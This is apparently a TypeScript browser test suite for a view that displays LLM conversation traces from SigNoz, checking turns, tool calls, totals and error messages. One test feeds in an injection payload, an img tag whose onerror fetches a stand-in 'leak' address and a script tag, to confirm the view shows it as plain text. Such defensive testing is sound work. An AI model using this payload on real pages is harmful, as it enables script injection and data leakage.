// The thread page as a reader sees it in a host: the conversation it draws,
// the totals over it, and what it says when it cannot draw one. Each case
// runs in a 700 px frame in the light theme and a 360 px frame in the dark one.

import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { after, test } from "node:test";

import { FAULT_TEXT, RESULT_WAIT_MS } from "../src/shared/fallbacks.ts";
import { LONG_ANSWER, TRACE, conversation, llm, message, output, result, span, text } from "../src/thread/fixtures.ts";
import { LATE_RESULT, MAX_TEXT_LENGTH, NO_AI_SPANS } from "../src/thread/model.ts";
import { THEME_FAILS, announcedDuring, closeBrowser, draw, inEachFrame, liveTexts, settle, show, texts } from "./harness.ts";
import type { Frame, Show } from "./harness.ts";

after(closeBrowser);

function threadIn(frame: Frame, extra: Partial<Show> = {}): Show {
	return { view: "thread", width: frame.width, theme: frame.theme, ...extra };
}

const input = { traceId: TRACE };
const call = { input, result: result({ spans: conversation() }) as Record<string, unknown> };

test("the conversation reads by turn: the prompt by role, the work behind a summary, and the answer", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), call);
		await shown.frame.waitForSelector(".turn");
		assert.deepEqual(await texts(shown.frame, ".turn-title"), ["Turn 1", "Turn 2"], label);
		// The system message starts closed, as in the SigNoz UI; the user's words are open.
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) .prompt > .message > summary.role, .turn:nth-child(1) .prompt > .message > div.role"), ["System", "User"], label);
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) .prompt .role-user .text"), ["I was charged twice for order ord_7719, please refund the duplicate charge."], label);
		// The work is closed behind what it holds; the answer is open.
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) > .work > summary"), ["Work: 2 model calls, 2 tool calls, 1 agent span, 1 error"], label);
		assert.equal(await shown.frame.$eval(".turn:nth-child(1) > .work", (node) => (node as HTMLDetailsElement).open), false, label);
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) > .card.answer > .message .text"), ["I could not refund the duplicate charge: the card network timed out. Please try again in a few minutes."], label);
		assert.ok((await texts(shown.frame, ".turn:nth-child(1) > .card.answer .facts"))[0].startsWith("gpt-4o · 1.2 s · 1,180 in / 61 out tokens"), label);
		await settle(shown, label);
	});
});

test("a tool call sits with its result and the span that ran it, and an error is marked in words", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), call);
		await shown.frame.waitForSelector(".turn");
		await shown.frame.click(".turn:nth-child(1) > .work > summary");
		await shown.frame.waitForSelector(".work[open] .call");
		const calls = await shown.frame.$$eval(".work .card > .message .call", (nodes) =>
			nodes.map((node) => ({
				name: node.querySelector(".tool-name")?.textContent,
				ran: node.querySelector(".ran")?.textContent,
				error: node.querySelector(".error-badge")?.textContent ?? "",
				result: node.querySelector(".call-result")?.textContent,
			})),
		);
		assert.deepEqual(
			calls.map(({ name, ran, error }) => ({ name, ran, error })),
			[
				{ name: "lookup_order", ran: "ran in execute_tool lookup_order, 120 ms", error: "" },
				{ name: "refund_payment", ran: "ran in execute_tool refund_payment, 3 s", error: "Error" },
			],
			label,
		);
		assert.ok(calls[0].result?.includes(`"order_id": "ord_7719"`), `${label}: ${calls[0].result}`);
		assert.equal(calls[1].result, "Resulterror: card network timeout", label);
		// Where the next model call received the result, a mark says it is shown with its call.
		assert.deepEqual(await texts(shown.frame, ".work .card > .message .moved"), ["Result of lookup_order: shown with its call."], label);
		// The replayed conversation is one closed disclosure per call.
		assert.deepEqual(await texts(shown.frame, ".work .card .repeated > summary"), ["3 earlier messages, repeated from above"], label);
		await settle(shown, label);
	});
});

test("a result captured from SigNoz draws its prompt, its tool call with the result, and its answer", async () => {
	const captured = JSON.parse(readFileSync(new URL("../src/thread/fixtures/captured.json", import.meta.url), "utf8")) as Record<string, unknown>;
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), { input: { traceId: "0b84fef47beb49a6a6a5bda4f72ffa26" }, result: captured });
		await shown.frame.waitForSelector(".turn");
		assert.deepEqual(await texts(shown.frame, ".prompt .role-user .text"), ["Where is order ord_7719?"], label);
		assert.deepEqual(await texts(shown.frame, ".card.answer > .message .text"), ["Order ord_7719 has shipped."], label);
		await shown.frame.click(".work > summary");
		await shown.frame.waitForSelector(".work[open] .card > .message .call");
		assert.deepEqual(await texts(shown.frame, ".work .card > .message .call .tool-name"), ["lookup_order"], label);
		assert.ok((await texts(shown.frame, ".work .card > .message .call .call-result"))[0].includes(`"status": "shipped"`), label);
		await settle(shown, label);
	});
});

test("the totals sit on top, and a long answer shows its start until the reader asks for the rest", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), call);
		await shown.frame.waitForSelector(".totals");
		const totals = await shown.frame.$$eval(".total", (rows) => rows.map((row) => `${row.querySelector("dt")?.textContent}: ${row.querySelector("dd")?.textContent}`));
		assert.deepEqual(totals, ["Spans shown: 7", "LLM calls: 4", "Tool calls: 2", "Models: gpt-4o", "Tokens: 4,310 in / 380 out (1,024 cache read)", "Cost: $0.01853", "Duration: 9.38 s", "Errors: 1 span in the trace, 1 shown here"], label);

		const answer = ".turn:nth-child(2) > .card.answer > .message";
		assert.deepEqual(await texts(shown.frame, `${answer} .text`), [`${LONG_ANSWER.slice(0, MAX_TEXT_LENGTH)}…`], label);
		await shown.frame.focus(`${answer} .more`);
		await shown.page.keyboard.press("Enter");
		await shown.frame.waitForSelector(`${answer} .more[aria-expanded=true]`);
		assert.deepEqual(await texts(shown.frame, `${answer} .text`), [LONG_ANSWER], label);
		assert.deepEqual(await texts(shown.frame, `${answer} .more`), ["Show less"], label);
		await settle(shown, label);
	});
});

test("markup, an image address, and inline data in a message stay words: no image, no link, no request", async () => {
	const hostile = result({
		spans: [
			span({
				id: "a",
				name: "chat gpt-4o",
				at: 0,
				took: 10,
				attributes: llm(1, 1),
				input: [
					message(
						"user",
						text(`<img src="https://example.invalid/x.png" onerror="fetch('https://example.invalid/leak')"> ![chart](https://example.invalid/chart.png) <a href="https://example.invalid">link</a>`),
						{ type: "uri", modality: "image", uri: "https://example.invalid/cat.png", mime_type: "image/png" },
						{ type: "blob", modality: "image", content: "iVBORw0KGgoAAAANSUhEUg==", mime_type: "image/png" },
					),
				],
				output: [output("stop", text("<script>parent.postMessage('x','*')</script>done"))],
			}),
		],
	}) as Record<string, unknown>;
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), { input, result: hostile });
		await shown.frame.waitForSelector(".turn");
		assert.equal(await shown.frame.$$eval("#app img, #app a, #app script, #app [src], #app [href]", (nodes) => nodes.length), 0, label);
		assert.ok((await texts(shown.frame, ".prompt .text"))[0].startsWith(`<img src="https://example.invalid/x.png"`), label);
		assert.deepEqual(await texts(shown.frame, ".prompt .media"), ["Image (image/png) at https://example.invalid/cat.png, not loaded.", "Image (image/png): 24 characters of inline base64 data, not shown."], label);
		await settle(shown, label);
	});
});

test("a failed call, a trace without AI spans, and a result of another shape each say what happened", async () => {
	await inEachFrame(async (frame, label) => {
		const failed = await draw(threadIn(frame), { input, result: { isError: true, content: [{ type: "text", text: "SigNoz said no" }] } });
		await failed.frame.waitForSelector("[role=alert]");
		assert.deepEqual(await texts(failed.frame, "[role=alert]"), ["Could not read the conversation: SigNoz said no"], label);
		await settle(failed, `${label} error`);

		const empty = await draw(threadIn(frame), { input, result: result({ spans: [] }) as Record<string, unknown> });
		await empty.frame.waitForSelector(".message:not(.pending)");
		assert.deepEqual(await texts(empty.frame, "p.message"), [NO_AI_SPANS], label);
		await settle(empty, `${label} empty`);

		const other = await draw(threadIn(frame), { input, result: { content: [{ type: "text", text: "not json" }] } });
		await other.frame.waitForSelector(".message:not(.pending)");
		assert.deepEqual(await texts(other.frame, "p.message"), ["This result holds no conversation in a shape this view reads."], label);
		await settle(other, `${label} other shape`);

		const unread = await draw(threadIn(frame), { input, result: result({ spans: [...conversation(), { name: "no id" }] }) as Record<string, unknown> });
		await unread.frame.waitForSelector(".turn");
		assert.deepEqual(await texts(unread.frame, ".panel-note"), ["1 span of the result is not in a shape this view can read, so it is left out."], label);
		await settle(unread, `${label} unread`);
	});
});

test("a host that connects and sends no result gets a late message, and the conversation draws when it comes", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await show(threadIn(frame, { clock: true }));
		await shown.frame.waitForSelector(".pending");
		await shown.page.clock.runFor(RESULT_WAIT_MS + 1_000);
		assert.deepEqual(await texts(shown.frame, "p.message"), [LATE_RESULT], label);
		// One live region says it, and a redraw for a new locale does not say it again.
		assert.deepEqual(await liveTexts(shown.frame), [LATE_RESULT], label);
		assert.deepEqual(await announcedDuring(shown.frame, () => shown.change({ locale: "en-GB" })), [], `${label}: announced again after a locale change`);
		await shown.input(input);
		await shown.result(call.result);
		await shown.frame.waitForSelector(".turn");
		assert.ok(!(await shown.frame.evaluate(() => document.body.innerText)).includes(LATE_RESULT), `${label}: still says the result is late`);
		await settle(shown, label);
	});
});

test("an error while the conversation is drawn ends in a visible message, and the title stays", async () => {
	// Drawing a card fails.
	const failingCard = `
const real = Element.prototype.setAttribute;
Element.prototype.setAttribute = function (name, value) {
	if (name === "aria-label" && String(value).startsWith("LLM call")) {
		throw new Error("a card could not be drawn, as the test asked");
	}
	return real.call(this, name, value);
};`;
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame, { breakFrame: failingCard }), call);
		await shown.frame.waitForSelector("[role=alert]");
		assert.deepEqual(await texts(shown.frame, "[role=alert]"), [`Display error: ${FAULT_TEXT}`], label);
		assert.deepEqual(await texts(shown.frame, ".title"), [`Thread of trace ${TRACE}`], label);
		await settle(shown, label, { errors: /as the test asked/, fault: true });
	});
});

test("an error in a host message the view handles ends in a visible message, and the conversation stays", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame, { breakFrame: THEME_FAILS }), call);
		await shown.frame.waitForSelector(".turn");
		await shown.frame.evaluate(() => Object.assign(window, { failTheme: true }));
		await shown.change({ theme: frame.theme === "dark" ? "light" : "dark" });
		await shown.frame.waitForSelector("[role=alert]");
		assert.deepEqual(await texts(shown.frame, "[role=alert]"), [`Display error: ${FAULT_TEXT}`], label);
		assert.equal((await texts(shown.frame, ".turn")).length, 2, label);
		await settle(shown, label, { fault: true });
	});
});
